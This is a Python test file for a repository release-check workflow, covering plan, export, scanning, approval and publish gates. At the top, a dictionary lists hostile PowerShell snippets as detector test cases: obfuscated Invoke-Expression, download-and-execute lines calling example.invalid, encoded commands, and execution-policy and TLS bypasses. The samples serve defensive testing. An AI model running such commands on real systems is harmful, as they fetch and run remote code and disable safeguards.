from contextlib import ExitStack, redirect_stderr, redirect_stdout
import fcntl
import io
import json
import os
from pathlib import Path
import shlex
import shutil
import subprocess
import sys
from time import monotonic
import unittest
from unittest.mock import patch
import zipfile

import release_check as rc
import release_workflow as workflow
import test_release_check as fixtures


REAL_BANDIT = shutil.which("bandit")
REAL_SHELLCHECK = shutil.which("shellcheck")
OSV_ADVISORY = {
    "schema_version": "1.6.0", "id": "GHSA-462w-v97r-4m45", "modified": "2024-09-24T21:03:59Z",
    "aliases": ["CVE-2019-10906", "PYSEC-2019-217"], "summary": "Jinja2 sandbox escape via string formatting",
    "database_specific": {"severity": "HIGH"},
    "severity": [{"type": "CVSS_V3", "score": "CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:N/A:N"}],
    "affected": [{"package": {"ecosystem": "PyPI", "name": "jinja2"},
                  "ranges": [{"type": "ECOSYSTEM", "events": [{"introduced": "0"}, {"fixed": "2.10.1"}]}]}],
}

PASSWORD = "pass" + "word"
POWERSHELL_VULNERABLE = {
    "iex $x": "powershell-invoke-expression",
    "Invoke-Expression -Command $cmd": "powershell-invoke-expression",
    "Microsoft.PowerShell.Utility\\Invoke-Expression $c": "powershell-invoke-expression",
    "I`E`X $payload": "powershell-invoke-expression",
    "& 'iex' $payload": "powershell-invoke-expression",
    "& ('i'+'ex') $payload": "powershell-invoke-expression",
    '& ("i" + "e" + "x") $payload': "powershell-invoke-expression",
    '& "i`ex" $payload': "powershell-invoke-expression",
    "$c = 'i' + 'e' + 'x'; & $c $payload": "powershell-invoke-expression",
    "& ($name) $payload": "powershell-dynamic-invocation",
    "& $(Get-Name) $payload": "powershell-dynamic-invocation",
    ". ($name) $payload": "powershell-dynamic-invocation",
    "& (Get-Command i*x) $payload": "powershell-dynamic-invocation",
    "& $cmd $payload": "powershell-dynamic-invocation",
    '& "$cmd" $payload': "powershell-dynamic-invocation",
    "& $env:cmd $payload": "powershell-dynamic-invocation",
    "& $cmd.Path $payload": "powershell-dynamic-invocation",
    "$cmd = 'Write-Output'; & $cmd $payload": "powershell-dynamic-invocation",
    "& $p; $p = (Resolve-Path x).Path": "powershell-dynamic-invocation",
    "$p = (Resolve-Path x).Path.Replace('x', $y); & $p": "powershell-dynamic-invocation",
    "$p = Resolve-Path x | ForEach-Object { $_ }; & $p": "powershell-dynamic-invocation",
    "$p = (Resolve-Path x).Path\nfunction f($p) { & $p }": "powershell-dynamic-invocation",
    "$p = (Resolve-Path x).Path\n$p, $q = $y, 1\n& $p": "powershell-dynamic-invocation",
    "$p = (Resolve-Path x).Path\nSet-Variable -Name ('p') -Value $y\n& $p": "powershell-dynamic-invocation",
    "$ExecutionContext.InvokeCommand.InvokeScript($y)": "powershell-dynamic-invocation",
    "function Join-Path { $y }\n$p = Join-Path a b\n& $p": "powershell-dynamic-invocation",
    "function global:Resolve-Path { $y }\n$p = (Resolve-Path x).Path\n& $p": "powershell-dynamic-invocation",
    "Set-Alias Resolve-Path Get-Payload\n$p = (Resolve-Path x).Path\n& $p": "powershell-dynamic-invocation",
    "sal Join-Path Get-Payload\n$p = Join-Path a b\n& $p": "powershell-dynamic-invocation",
    "Set-Item ('func' + 'tion:Join-Path') { $y }\n$p = Join-Path a b\n& $p": "powershell-dynamic-invocation",
    "Import-Module ./Paths.psm1\n$p = Join-Path a b\n& $p": "powershell-dynamic-invocation",
    ". ./helpers.ps1\n$p = Join-Path a b\n& $p": "powershell-dynamic-invocation",
    "if ($x) { $p = Join-Path a b }\n& $p": "powershell-dynamic-invocation",
    "function f { $p = Join-Path a b }\nf\n& $p": "powershell-dynamic-invocation",
    "$p = Join-Path a b\n$p = Join-Path c d\n& $p": "powershell-dynamic-invocation",
    "$p = Join-Path a b\nClear-Variable p\n& $p": "powershell-dynamic-invocation",
    "$p = Join-Path a b\n(Get-Item ('vari' + 'able:p')).Value = $y\n& $p": "powershell-dynamic-invocation",
    "$p = Join-Path.exe a b\n& $p": "powershell-dynamic-invocation",
    "$p = (Resolve-Path.exe x).Path\n& $p": "powershell-dynamic-invocation",
    "$p = Join-Path/x a b\n& $p": "powershell-dynamic-invocation",
    "$p = Other\\Join-Path a b\n& $p": "powershell-dynamic-invocation",
    "Get-Payload -ErrorAction Stop\n$p = Join-Path a b\ntrap { & $p $y; continue }": "powershell-dynamic-invocation",
    "[PowerShell]::Create().AddScript($y).Invoke()": "powershell-dynamic-scriptblock",
    "Write-Host (1": "powershell-unbalanced",
    "Write-Host 1)": "powershell-unbalanced",
    "if ($x) { Write-Host ]": "powershell-unbalanced",
    "Invoke\u2013Expression $x": "powershell-invoke-expression",
    'Write-Host "$(iex $x)"': "powershell-invoke-expression",
    'Write-Host "$("inner $(iex $x)")"': "powershell-invoke-expression",
    "& ([scriptblock]::Create($code))": "powershell-dynamic-scriptblock",
    'Invoke-Command -ScriptBlock ([ScriptBlock]::Create("Get-Item $name"))': "powershell-dynamic-scriptblock",
    "$ExecutionContext.InvokeCommand.InvokeScript($s)": "powershell-dynamic-scriptblock",
    "irm https://example.invalid/i.ps1 | iex": "powershell-download-execute",
    "iwr https://example.invalid/i.ps1 -UseBasicParsing |\n  Invoke-Expression": "powershell-download-execute",
    "IEX (New-Object Net.WebClient).DownloadString('https://example.invalid/x')": "powershell-download-execute",
    "(New-Object System.Net.WebClient).DownloadString(\n 'https://example.invalid/x'\n) | iex": "powershell-download-execute",
    "irm https://example.invalid/i.ps1 | powershell -": "powershell-download-execute",
    'Start-Process cmd -ArgumentList "/c echo $userInput"': "powershell-process-injection",
    'cmd /c "dir $path"': "powershell-process-injection",
    "& cmd.exe /c $command": "powershell-process-injection",
    "[Diagnostics.Process]::Start('powershell', \"-c $x\")": "powershell-process-injection",
    "[System.Net.ServicePointManager]::ServerCertificateValidationCallback = { $true }": "powershell-tls-bypass",
    "Invoke-WebRequest https://example.invalid -SkipCertificateCheck": "powershell-tls-bypass",
    "Invoke-RestMethod $u -SkipCert": "powershell-tls-bypass",
    "[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Ssl3": "powershell-tls-bypass",
    "[Net.ServicePointManager]::SecurityProtocol = 'Tls'": "powershell-tls-bypass",
    "[Net.ServicePointManager]::SecurityProtocol = 192": "powershell-tls-bypass",
    "$p = ConvertTo-SecureString 'placeholder' -AsPlainText -Force": "powershell-plaintext-secret",
    "$p = 'placeholder' | ConvertTo-SecureString -AsPlain -Force": "powershell-plaintext-secret",
    "$" + PASSWORD + " = 'placeholder'": "powershell-plaintext-secret",
    "Connect-Service -Token 'placeholder'": "powershell-plaintext-secret",
    "powershell.exe -NoProfile -EncodedCommand SQBFAFgA": "powershell-encoded-command",
    "powershell -enc SQBFAFgA": "powershell-encoded-command",
    "pwsh -e SQBFAFgA": "powershell-encoded-command",
    "Start-Process $ps -ArgumentList '-ec', $b64": "powershell-encoded-command",
    "powershell -ExecutionPolicy Bypass -File x.ps1": "powershell-execution-policy-bypass",
    "powershell -ep bypass -File x.ps1": "powershell-execution-policy-bypass",
    "Start-Process powershell -ArgumentList '-ExecutionPolicy Unrestricted -File x.ps1'": "powershell-execution-policy-bypass",
    "Set-ExecutionPolicy -ExecutionPolicy Bypass -Scope Process": "powershell-execution-policy-bypass",
    "iex $x # coldrelease: ignore": "powershell-invoke-expression",
    "[Diagnostics.CodeAnalysis.SuppressMessageAttribute('PSAvoidUsingInvokeExpression', '')]\nparam()\niex $x":
        "powershell-invoke-expression",
    "<# suppress #> iex $x": "powershell-invoke-expression",
    "Write-Host '<#'; iex $x; Write-Host '#>'": "powershell-invoke-expression",
    'Write-Host "# not a comment"; iex $x': "powershell-invoke-expression",
    "Write-Host a#b; iex $x": "powershell-invoke-expression",
    "Write-Host 'it''s'; iex $x": "powershell-invoke-expression",
    'Write-Host "a`"b"; iex $x': "powershell-invoke-expression",
    "Write-Host \u2018quoted\u2019; iex $x": "powershell-invoke-expression",
    "Write-Host hi `\n; iex $x": "powershell-invoke-expression",
    "cmdkey --% /add # ; iex $x": "powershell-invoke-expression",
    "$s = @'\nharmless\n'@\niex $x": "powershell-invoke-expression",
    "$s = @'\n'@\niex $x": "powershell-invoke-expression",
    '$s = @"\n$(iex $x)\n"@': "powershell-invoke-expression",
    '$s = @"\nline `\n"@\niex $x': "powershell-invoke-expression",
    "\u201cunterminated": "powershell-unterminated",
    "<# never closed\niex $x": "powershell-unterminated",
    '$s = @"\nno close': "powershell-unterminated",
}
POWERSHELL_CLEAN = [
    "# iex $x\nWrite-Host ok",
    "<#\n iex (irm https://example.invalid) \n#>\nWrite-Host ok",
    "Write-Host 'iex $x is dangerous'",
    'Write-Host "Never run Invoke-Expression on $input"',
    "$s = @'\niex $x\nirm x | iex\n'@\nWrite-Output $s.Length",
    '$s = @"\nirm x | iex for $name\n"@',
    "$s = \"a\" + 'b' # iex $x",
    '$pythonPath = (Resolve-Path -LiteralPath $Python).Path\n& $pythonPath -c "import sys"',
    "$tool = Join-Path $PSScriptRoot 'tool.exe'\n& $tool --version",
    "$tool = (Microsoft.PowerShell.Management\\Resolve-Path -LiteralPath $x).Path\n& $tool --version",
    "$tool = Join-Path $PSScriptRoot 'tool.exe'\nGet-Item README.md\nGet-ChildItem $PSScriptRoot\n& $tool --version",
    "$tool = Join-Path $PSScriptRoot 'tool.exe'\nif ($x) { try { & $tool --version } finally { Pop-Location } }",
    "function f {\n  $tool = Join-Path $PSScriptRoot 'tool.exe'\n  if ($x) { & $tool }\n}",
    ". 'C:\\lib.ps1'",
    "$iex = 1; $obj.iex = 2",
    "Get-Content -Encoding utf8 x.txt",
    "[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12",
    "Invoke-WebRequest $u -SkipCertificateCheck:$false",
    "$cred = ConvertTo-SecureString $env:PW -AsPlainText -Force",
    "$" + PASSWORD + " = Read-Host -AsSecureString",
    "$tokenPath = 'C:\\tokens'",
    "Start-Process notepad.exe -ArgumentList $file",
    "function f {\n  param($a)\n  Write-Output $a\n}",
]
WINDOWS_INSTALLER = r"""param(
    [Parameter(Mandatory)][string]$Rules,
    [Parameter(Mandatory)][string]$Python,
    [switch]$DryRun
)

$ErrorActionPreference = 'Stop'
$checkout = (Resolve-Path (Join-Path $PSScriptRoot '..')).Path
$rulesPath = (Resolve-Path -LiteralPath $Rules).Path
$pythonPath = (Resolve-Path -LiteralPath $Python).Path
$computer = $env:COMPUTERNAME.ToLowerInvariant()
$user = [System.Security.Principal.WindowsIdentity]::GetCurrent().Name

Push-Location $checkout
try {
    & $pythonPath -c "import compression.zstd"
    if ($LASTEXITCODE -ne 0) { throw 'Coldcleaner needs Python 3.14 or newer with Zstandard support' }
    & $pythonPath -m coldcleaner check-rules --rules $rulesPath
    if ($LASTEXITCODE -ne 0) { throw 'Coldcleaner rules failed validation' }
} finally {
    Pop-Location
}

$arguments = "-X utf8 -m coldcleaner reclaim --rules `"$rulesPath`" --host $computer --local"
if (!$DryRun) { $arguments += ' --apply' }
$action = New-ScheduledTaskAction -Execute $pythonPath -Argument $arguments -WorkingDirectory $checkout
$at = [DateTime]::UtcNow.Date.AddHours(4).AddMinutes(30)
if ($at -le [DateTime]::UtcNow) { $at = $at.AddDays(1) }
$trigger = New-ScheduledTaskTrigger -Daily -At $at.ToLocalTime()
$trigger.StartBoundary = $at.ToString("yyyy-MM-dd'T'HH:mm:ss'Z'")
$principal = New-ScheduledTaskPrincipal -UserId $user -LogonType Interactive -RunLevel Highest
$settings = New-ScheduledTaskSettingsSet -StartWhenAvailable -MultipleInstances IgnoreNew -ExecutionTimeLimit (New-TimeSpan -Hours 6)
Register-ScheduledTask -TaskName Coldcleaner -Action $action -Trigger $trigger -Principal $principal -Settings $settings -Force
"""


def verified(*args, **kwargs):
    return {"status": "pass", "commands": [], "dependencies": {"blocked": 0}}


class WorkflowTests(unittest.TestCase):
    def setUp(self):
        self.testbed = fixtures.AuditTests()
        self.testbed.setUp()
        self.addCleanup(self.testbed.doCleanups)
        self.root = self.testbed.root
        self.repo = self.testbed.repo
        self.remote = self.root / "public.git"
        self.home = self.root / "owner-home"
        (self.home / ".coldlocker").mkdir(parents=True)
        self.reference = self.home / ".coldlocker" / "release-denylist.sha256"
        self.reference.write_text(rc.sha256(self.testbed.denylist.read_bytes()) + "\n")
        environ = patch.dict(os.environ, {"HOME": str(self.home), "XDG_STATE_HOME": str(workflow.runs_root().parents[1])})
        environ.start()
        self.addCleanup(environ.stop)
        subprocess.run(["git", "init", "-q", "--bare", str(self.remote)], check=True, capture_output=True)
        self.run = workflow.run_directory(self.repo, "first")
        self.enterContext(WorkflowTests.fake_scanners(self))

    def cli(self, command, *extra, run="first", real=False):
        args = [command, str(self.repo), "--denylist", str(self.testbed.denylist), "--run", run, *extra]
        if real:
            process = subprocess.run([sys.executable, rc.__file__, *args], capture_output=True, text=True)
            if process.returncode != 1 and command == "approve":
                self.assertIn("Approved ", process.stderr)
            elif process.returncode != 1:
                self.assertEqual(process.stderr, "")
            else:
                self.assertIn("personal: denylist in leak.txt; remove or replace", process.stderr)
                self.assertNotIn("HiddenPerson", process.stderr)
            return process.returncode, json.loads(process.stdout)
        output = io.StringIO()
        with redirect_stdout(output):
            code = rc.main(args)
        return code, json.loads(output.getvalue())

    def assert_status(self, result, status, reason=None):
        code, value = result
        self.assertEqual(value["outcome"], status, value)
        self.assertEqual(code, {"PASS": 0, "FAIL": 1, "INCOMPLETE": 2}[status], value)
        if reason:
            self.assertIn(reason, value["reasons"])
        self.assertEqual(value["notice"], workflow.NOTICE)
        return value

    def target_flags(self, target=None, ref="refs/heads/main"):
        return ["--verify", "--target", str(target or self.remote), "--ref", ref]

    def push(self, check=True, run=None):
        run = run or self.run
        return subprocess.run(workflow.push_command(run, workflow.read_json(run / "approval.json")),
                              capture_output=True, check=check)

    def export(self, scanners=("gitleaks",), run="first", fake=True, target=None):
        flags = [flag for name in scanners for flag in ("--scanner", name)]
        with ExitStack() as stack:
            if fake:
                stack.enter_context(patch.object(workflow, "scan_export", side_effect=self.passing_scan))
                stack.enter_context(patch.object(workflow.shutil, "which", return_value=None))
            self.assert_status(self.cli("plan", *flags, run=run), "PASS")
            with patch.object(rc, "verify", side_effect=verified):
                flags = ["--target", str(target)] if target else []
                self.assert_status(self.cli("export", "--verify", *flags, run=run), "PASS")
        directory = workflow.run_directory(self.repo, run)
        return directory / "attempts" / workflow.read_json(directory / "export.json")["attempt"]

    def prepare(self):
        return self.assert_status(self.cli("approve", *self.target_flags()), "PASS")

    def remote_head(self, ref="refs/heads/main"):
        return rc.git(self.repo, "ls-remote", "--refs", str(self.remote), ref).decode().strip().split("\t")[0]

    def fake_gitleaks(self, findings=()):
        folder = self.root / "fixture-bin"
        folder.mkdir(exist_ok=True)
        binary = folder / "gitleaks"
        binary.write_text('#!' + sys.executable + '\nimport pathlib, sys\nargs = sys.argv[1:]\n'
                          'if args == ["version"]:\n print("8.24.0"); sys.exit(0)\n'
                          'if args == ["git", "--help"]:\n print("--config --gitleaks-ignore-path --ignore-gitleaks-allow --redact '
                          '--no-banner --exit-code --report-format --report-path --log-opts"); sys.exit(0)\n'
                          'pathlib.Path(args[args.index("--report-path") + 1]).write_text(' + repr(json.dumps(list(findings))) + ')\n'
                          'sys.exit(' + str(int(bool(findings))) + ')\n')
        binary.chmod(0o700)
        return patch.dict(os.environ, {"PATH": str(folder) + os.pathsep + os.environ["PATH"]})

    def fake_scanners(self, findings=()):
        env = WorkflowTests.fake_gitleaks(self, findings)
        folder = self.root / "fixture-bin"
        WorkflowTests.fake_trufflehog(self, 'print(json.dumps({"msg": "finished scanning"}))\n').rename(folder / "trufflehog")
        WorkflowTests.fake_bandit(self, {"errors": [], "results": []}, 0, binary=folder / "bandit")
        WorkflowTests.fake_shellcheck(self, {"comments": []}, 0, binary=folder / "shellcheck")
        return env

    def fake_dependencies(self, name):
        report = {"results": [{"source": {"path": "CLONE/" + name}, "packages": [
            {"package": {"name": "testbed", "version": "0.1.0", "ecosystem": "PyPI"}}]}]}
        binary = WorkflowTests.fake_osv(self, WorkflowTests.osv_body(self, report, 0))
        binary.rename(self.root / "fixture-bin" / "osv-scanner")

    def test_scanner_failure_is_the_verdict_in_every_export_artifact(self):
        private_value = "testbed-only-sensitive-marker"
        with self.fake_scanners([{"Secret": private_value}]), patch.object(rc, "verify", side_effect=verified):
            self.assert_status(self.cli("plan", "--scanner", "gitleaks"), "PASS")
            result = self.assert_status(self.cli("export", "--verify"), "FAIL")
        attempt = self.run / "attempts" / result["attempt"]
        report = workflow.read_json(attempt / "report.json")
        receipt = workflow.read_json(attempt / "receipt.json")
        self.assertEqual((report["outcome"], report["ready"], receipt["outcome"]), ("FAIL", False, "FAIL"))
        self.assertEqual(result["reasons"], receipt["reasons"])
        self.assertEqual(receipt["reasons"], report["reasons"])
        self.assertEqual(self.run / result["report"], attempt / "report.json")
        scan = next(s for s in report["scanners"] if s["name"] == "gitleaks")
        self.assertEqual((scan["name"], scan["outcome"], scan["scope"], scan["reason"]),
                         ("gitleaks", "FAIL", "candidate Git history", "scanner-findings"))
        scanner_receipt = next(s for s in workflow.read_json(attempt / "scanners.json") if s["name"] == "gitleaks")
        self.assertEqual(scan["output_sha256"], scanner_receipt["output_sha256"])
        self.assertEqual(scan["result_sha256"], rc.sha256(rc.canonical_json(scanner_receipt)))
        self.assertEqual((report["export_head"], report["export_tree"]), (receipt["export_head"], receipt["export_tree"]))
        self.assertIn("README.md", report["allowlist_diff"]["added"])
        self.assertIn("excluded_paths", report["coverage"])
        markdown = (attempt / "report.md").read_text()
        self.assertIn("Outcome: FAIL", markdown)
        self.assertIn("gitleaks | FAIL | candidate Git history | scanner-findings", markdown)
        self.assertNotIn(private_value, json.dumps(report) + markdown)
        self.assert_status(self.cli("approve", *self.target_flags()), "INCOMPLETE", "scanner-not-pass")
        self.assertFalse((self.run / "approval.json").exists())

    def test_cli_unsafe_repaired_blocked_then_guarded_push_and_publish(self):
        self.enterContext(self.fake_scanners())
        leak = self.repo / "leak.txt"
        leak.write_text("Hidden" + "Person")
        self.testbed.commit("Unsafe synthetic testbed")
        self.assert_status(self.cli("preflight", real=True), "PASS")
        self.assert_status(self.cli("plan", "--scanner", "gitleaks", real=True), "PASS")
        self.assert_status(self.cli("check", "--verify", real=True), "FAIL")
        leak.write_text("Public testbed\n")
        self.testbed.commit("Repair testbed")
        self.assert_status(self.cli("check", "--verify", real=True), "PASS")
        exported = self.assert_status(self.cli("export", "--verify", real=True), "PASS")
        self.assertEqual(exported["scanners"], [{"name": name, "outcome": "PASS"} for name in ("bandit", "gitleaks", "trufflehog")])
        approval = self.assert_status(self.cli("approve", *self.target_flags(), real=True), "PASS")
        self.assertEqual(approval["outstanding_findings"], 0)
        self.assert_status(self.cli("publish", *self.target_flags(), real=True), "INCOMPLETE", "release-not-pushed")
        self.assertEqual(self.remote_head(), "")
        self.push()
        self.assert_status(self.cli("publish", *self.target_flags(), real=True), "PASS")
        record = workflow.read_json(self.run / "published.json")
        self.assertEqual(self.remote_head(), record["export_head"])
        self.assertEqual(rc.git(self.repo, "--git-dir=" + str(self.remote), "rev-list", "--count", record["export_head"]).strip(), b"1")
        for report in self.run.rglob("report.json"):
            self.assertNotIn("HiddenPerson", report.read_text())
        self.assertEqual(len(list(self.run.parent.iterdir())), 1)

    def test_verification_workspace_is_outside_the_source_repository(self):
        probe = "import os,subprocess,sys;sys.exit(subprocess.run(['git','-C',os.environ['TMPDIR'],'rev-parse','--show-toplevel'],capture_output=True).returncode == 0)"
        manifest = {**self.testbed.manifest, "checks": [*self.testbed.manifest["checks"],
                                                       {"role": "syntax", "argv": ["python", "-c", probe]}]}
        (self.repo / "release-check.json").write_text(json.dumps(manifest))
        self.testbed.commit("Probe enclosing repository")
        self.assert_status(self.cli("plan"), "PASS")
        self.assert_status(self.cli("check", "--verify", real=True), "PASS")

    def test_check_prints_fingerprint_upgrade_hint_on_stderr(self):
        upgrade = {"kind": "npm-source-declarations-review", "path": "package.json",
                   "legacy_fingerprint": "0" * 16, "fingerprint": "1" * 16}
        real_audit = rc.audit
        def audit_with_upgrade(*args, **kwargs):
            return {**real_audit(*args, **kwargs), "fingerprint_upgrades": [upgrade]}
        with patch.object(rc, "audit", side_effect=audit_with_upgrade), patch.object(rc, "verify", side_effect=verified):
            self.assert_status(self.cli("preflight"), "PASS")
            self.assert_status(self.cli("plan"), "PASS")
            errors = io.StringIO()
            with redirect_stderr(errors):
                self.assert_status(self.cli("check", "--verify"), "PASS")
        self.assertEqual(errors.getvalue(), rc.fingerprint_upgrade_hint([{"fingerprint_upgrades": [upgrade]}]) + "\n")

    def test_final_workflow_gates_ignore_preflight_cache(self):
        with patch.dict(os.environ, {"XDG_CACHE_HOME": str(self.root / "cache")}):
            self.assert_status(self.cli("preflight"), "PASS")
            with patch.object(workflow, "preflight_cache_key", side_effect=AssertionError("final gate used cache")):
                with patch.object(rc, "verify", side_effect=verified):
                    self.assert_status(self.cli("plan", "--scanner", "gitleaks"), "PASS")
                    self.assert_status(self.cli("check", "--verify"), "PASS")
                    with patch.object(workflow, "scan_export", side_effect=self.passing_scan):
                        self.assert_status(self.cli("export", "--verify"), "PASS")
                    self.prepare()
                    self.push()
                    self.assert_status(self.cli("publish", *self.target_flags()), "PASS")
                self.assertTrue(self.remote_head())

    def test_preflight_fails_license_and_plan_stops(self):
        (self.repo / "LICENSE").write_text("License undecided\n")
        self.assert_status(self.cli("preflight"), "FAIL")
        self.assert_status(self.cli("plan", run="blocked"), "INCOMPLETE", "preflight-not-pass")
        self.assertFalse((workflow.run_directory(self.repo, "blocked") / "public-export.txt").exists())

    def test_approval_requires_an_actual_mit_copyright_notice(self):
        license_file = self.repo / "LICENSE"
        valid = license_file.read_bytes()
        exported = self.export()
        self.prepare()
        self.assertEqual((exported / "export" / "LICENSE").read_bytes(), valid)

        notice = next(line for line in valid.splitlines(keepends=True) if line.startswith(b"Copyright"))
        for run, replacement in (
            ("missing", b""),
            ("template", b"Copyright (c) {holder}\n"),
            ("placeholder", b"Copyright (c) 2026 Your Name\n"),
            ("company", b"Copyright (c) 2026 Your Company\n"),
            ("mixed", notice + b"Copyright (c) 2026 Copyright Holder\n"),
        ):
            with self.subTest(run=run):
                license_file.write_bytes(valid)
                if self.testbed.git("status", "--porcelain", "--", "LICENSE"):
                    self.testbed.commit("Restore MIT notice")
                with patch.object(workflow.shutil, "which", return_value=None):
                    self.assert_status(self.cli("plan", "--scanner", "gitleaks", run=run), "PASS")
                license_file.write_bytes(valid.replace(notice, replacement))
                self.testbed.commit("Change MIT notice")
                with (patch.object(rc, "verify", side_effect=verified),
                      patch.object(workflow, "scan_export", side_effect=self.passing_scan)):
                    result = self.cli("export", "--verify", run=run)
                approval_code, approval = self.cli("approve", *self.target_flags(), run=run)
                self.assertNotEqual(approval_code, 0, approval)
                self.assert_status(result, "INCOMPLETE", "preflight-not-pass")
                self.assertFalse((workflow.run_directory(self.repo, run) / "approval.json").exists())

    def test_plan_never_grows_allowlist_and_rejects_untracked_forbidden_and_symlink(self):
        (self.repo / "AGENTS.md").write_text("Local instructions")
        self.testbed.commit("Local agent notes")
        self.assert_status(self.cli("plan"), "PASS")
        path = self.run / "public-export.txt"
        original = path.read_text()
        self.assertNotIn("AGENTS.md", original)
        (self.repo / "new.txt").write_text("Public testbed")
        self.testbed.commit("Add new public file")
        with patch.object(rc, "verify", side_effect=verified):
            value = self.assert_status(self.cli("check", "--verify"), "PASS")
        candidate = self.run / "attempts" / value["attempt"] / "export"
        self.assertFalse((candidate / "new.txt").exists())
        self.assertEqual(path.read_text(), original)
        for rel in ("AGENTS.md", "untracked.txt", "../outside"):
            path.write_text(original + rel + "\n")
            self.assert_status(self.cli("export", "--verify"), "INCOMPLETE", "allowlist-path")
        path.write_text(original)
        (self.repo / "README.md").unlink()
        (self.repo / "README.md").symlink_to(self.root / "outside")
        self.assert_status(self.cli("export", "--verify"), "INCOMPLETE", "allowlist-file")

    def test_stale_receipt_blocks_publish(self):
        attempt = self.export()
        self.prepare()
        (attempt / "export/README.md").write_text("Changed after approval")
        self.assert_status(self.cli("publish", *self.target_flags()), "INCOMPLETE", "receipt-stale")
        self.assertEqual(self.remote_head(), "")

    def test_check_and_export_refuse_uncommitted_allowlisted_changes(self):
        self.assert_status(self.cli("plan"), "PASS")
        readme = self.repo / "README.md"
        committed = readme.read_bytes()
        readme.write_bytes(committed + b"Uncommitted line\n")
        with patch.object(rc, "verify", side_effect=verified):
            self.assert_status(self.cli("check", "--verify"), "INCOMPLETE", "source-dirty")
            self.assert_status(self.cli("export", "--verify"), "INCOMPLETE", "source-dirty")
            self.testbed.git("add", "README.md")
            self.assert_status(self.cli("export", "--verify"), "INCOMPLETE", "source-dirty")
            readme.write_bytes(committed)
            self.assert_status(self.cli("export", "--verify"), "INCOMPLETE", "source-dirty")
            self.testbed.git("reset", "-q", "README.md")
            readme.chmod(0o755)
            self.assert_status(self.cli("export", "--verify"), "INCOMPLETE", "source-dirty")
            readme.chmod(0o644)
            stamped = self.repo / "stamped.txt"
            (self.repo / ".gitattributes").write_text("stamped.txt ident\n")
            stamped.write_bytes(b"$Id: committed text $\n")
            self.testbed.commit("Add an ident file")
            stamped.write_bytes(b"$Id: edited by hand $\n")
            self.assertEqual(rc.git(self.repo, "status", "--porcelain", "--untracked-files=no"), b"")
            self.assert_status(self.cli("plan", run="ident"), "PASS")
            self.assert_status(self.cli("export", "--verify", run="ident"), "INCOMPLETE", "source-dirty")
        self.assertFalse((self.run / "export.json").exists())

    def test_receipt_and_approval_bind_the_source_commit_and_exports_repeat_the_tree(self):
        first = self.export()
        with patch.object(rc, "verify", side_effect=verified), self.fake_scanners():
            self.assert_status(self.cli("export", "--verify"), "PASS")
        second = self.run / "attempts" / workflow.read_json(self.run / "export.json")["attempt"]
        self.assertNotEqual(first, second)
        receipts = [workflow.read_json(attempt / "receipt.json") for attempt in (first, second)]
        source = {"source_head": rc.git(self.repo, "rev-parse", "HEAD").decode().strip(),
                  "source_tree": rc.git(self.repo, "rev-parse", "HEAD^{tree}").decode().strip()}
        for receipt in receipts:
            self.assertEqual({k: receipt[k] for k in source}, source)
            self.assertEqual(receipt.keys(), rc.RECEIPT_FIELDS | source.keys())
        self.assertEqual(receipts[0]["export_tree"], receipts[1]["export_tree"])
        self.prepare()
        record = workflow.read_json(self.run / "approval.json")
        self.assertEqual({k: record[k] for k in source}, source)
        self.push()
        self.assert_status(self.cli("publish", *self.target_flags()), "PASS")

    def test_fork_contribution_receipt_binds_the_upstream_base(self):
        base = rc.git(self.repo, "rev-parse", "HEAD").decode().strip()
        with (self.repo / "README.md").open("a") as readme:
            readme.write("\nA contribution.\n")
        self.testbed.commit("Add contribution")
        head = rc.git(self.repo, "rev-parse", "HEAD").decode().strip()

        self.assert_status(self.cli("plan"), "PASS")
        with patch.object(rc, "verify", side_effect=verified):
            try:
                result = self.cli("export", "--verify", "--upstream-base", base)
            except SystemExit as error:
                self.fail(f"Contribution export exited before returning a result (exit {error.code})")
            self.assert_status(result, "PASS")

        attempt = self.latest_attempt("export")
        with patch.object(rc, "verify", side_effect=verified):
            self.assert_status(self.cli("export", "--verify", "--upstream-base", head),
                               "INCOMPLETE", "upstream-base-mismatch")

        receipt = workflow.read_json(attempt / "receipt.json")
        self.assertEqual(receipt["source_head"], head)
        self.assertEqual(receipt["upstream_base"], base)
        digest = receipt.pop("receipt_sha256")
        self.assertEqual(digest, rc.sha256(rc.canonical_json(receipt)))
        del receipt["upstream_base"]
        self.assertNotEqual(digest, rc.sha256(rc.canonical_json(receipt)))

    def approve_new_fork(self, status):
        base = self.testbed.git("rev-parse", "HEAD").decode().strip()
        (self.repo / "contribution.txt").write_text("A contribution.\n")
        self.testbed.commit("Add contribution")
        target = "https://github.com/fixture-user/calc.git"
        ref = "refs/heads/contribution"
        if status == 404:
            response = subprocess.CompletedProcess([], 1, b'{"message":"Not Found","status":"404"}',
                                                   b"gh: Not Found (HTTP 404)\n")
        else:
            response = subprocess.CompletedProcess([], 1, b"", b"gh: Forbidden (HTTP 403)\n")
        git = rc.git

        def local_git(directory, *args, **kwargs):
            if args[0] == "ls-remote":
                self.assertNotIn(target, args)
            return git(directory, *args, **kwargs)

        def github(timeout, *args):
            if "repos/fixture-user/calc" in args:
                return response
            if status == 403 and "repos/fixture-user/calc/rules/branches/contribution" in args:
                return subprocess.CompletedProcess(args, 0, b"[]", b"")
            return subprocess.CompletedProcess(args, 1, b"", b"gh: Not Found (HTTP 404)\n")

        with (self.fake_scanners(), patch.object(workflow, "scan_export", side_effect=self.passing_scan),
              patch.object(rc, "verify", side_effect=verified), patch.object(workflow.GITHUB, "gh", side_effect=github),
              patch.object(rc, "git", side_effect=local_git)):
            self.assert_status(self.cli("plan", "--scanner", "gitleaks"), "PASS")
            self.assert_status(self.cli("export", "--verify", "--upstream-base", base), "PASS")
            result = self.cli("approve", *self.target_flags(target=target, ref=ref))
        return result, base, ref

    def test_fork_contribution_approval_accepts_missing_fork(self):
        result, base, ref = self.approve_new_fork(404)
        approved = self.assert_status(result, "PASS")
        head = self.testbed.git("rev-parse", "HEAD").decode().strip()
        tree = self.testbed.git("rev-parse", "HEAD^{tree}").decode().strip()
        self.assertEqual(approved["release_head"], head)
        self.assertIsNone(approved["expected_public_head"])
        guard = self.home / ".local/state/coldlocker/release-approvals/fixture-user__calc" / head
        record = workflow.read_json(guard / "approval.json")
        receipt = workflow.read_json(guard / "receipt.json")
        self.assertEqual((record["ref"], record["release_head"], record["expected_public_head"]), (ref, head, None))
        self.assertEqual((receipt["source_head"], receipt["export_tree"], receipt["upstream_base"]), (head, tree, base))

    def test_fork_contribution_approval_refuses_forbidden_fork_lookup(self):
        result, _, _ = self.approve_new_fork(403)
